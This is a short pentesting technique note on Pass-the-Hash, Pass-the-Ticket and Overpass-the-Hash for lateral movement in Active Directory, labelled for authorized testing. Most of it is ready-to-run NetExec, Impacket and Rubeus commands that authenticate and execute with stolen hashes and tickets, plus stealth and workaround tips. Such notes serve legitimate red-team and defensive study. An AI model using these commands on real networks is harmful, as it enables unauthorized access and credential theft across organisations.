---
title: "Pass-the-Hash & Pass-the-Ticket"
description: "Authenticating with a stolen NT hash or Kerberos ticket instead of a password — the backbone of AD lateral movement."
category_label: "Technique"
---

Once you have an account's **NT hash** or a **Kerberos ticket**, you rarely need the
plaintext password to use it. **Pass-the-Hash (PtH)** authenticates over NTLM with
the hash; **Pass-the-Ticket (PtT)** injects a ticket and authenticates over
Kerberos; **Overpass-the-Hash** turns an NT/AES key into a fresh TGT. Together they
are how you move laterally across a domain. For authorized testing only.

## Pass-the-Hash (NTLM)

```bash
# NetExec — spray a hash across hosts, then exec
nxc smb <targets> -u <user> -H <NT-hash>
nxc smb <targets> -u <user> -H <NT-hash> -x whoami
# Impacket
impacket-psexec  -hashes :<NT-hash> <DOMAIN>/<user>@<target>
impacket-wmiexec -hashes :<NT-hash> <DOMAIN>/<user>@<target>
```

Local-account PtH (RID 500 / local admin) works even without the domain, which is
why a single reused local-admin hash can unlock a whole subnet.

## Pass-the-Ticket (Kerberos)

```bash
# Linux — use a .ccache
export KRB5CCNAME=$(pwd)/<ticket>.ccache
klist
impacket-psexec -k -no-pass <DOMAIN>/<user>@<target-fqdn>
```

```powershell
# Windows — inject a .kirbi with Rubeus
Rubeus.exe ptt /ticket:<ticket.kirbi>
```

## Overpass-the-Hash (hash → TGT)

```powershell
Rubeus.exe asktgt /user:<user> /rc4:<NT-hash> /ptt
# or /aes256:<AES-key> for a stealthier request
```

## Tips

- Kerberos needs the target's **FQDN**, not its IP — using an IP silently falls back
  to NTLM and PtT won't apply.
- PtH is blocked for accounts in **Protected Users** and where only AES keys are
  accepted; reach for Overpass-the-Hash or PtT there.
- Pairs naturally with [DCSync]({{ '/notes/dcsync/' | relative_url }}) (harvest the
  hashes) and with forged tickets —
  [Silver]({{ '/notes/silver-ticket/' | relative_url }}) and
  [Golden]({{ '/notes/golden-ticket/' | relative_url }}).
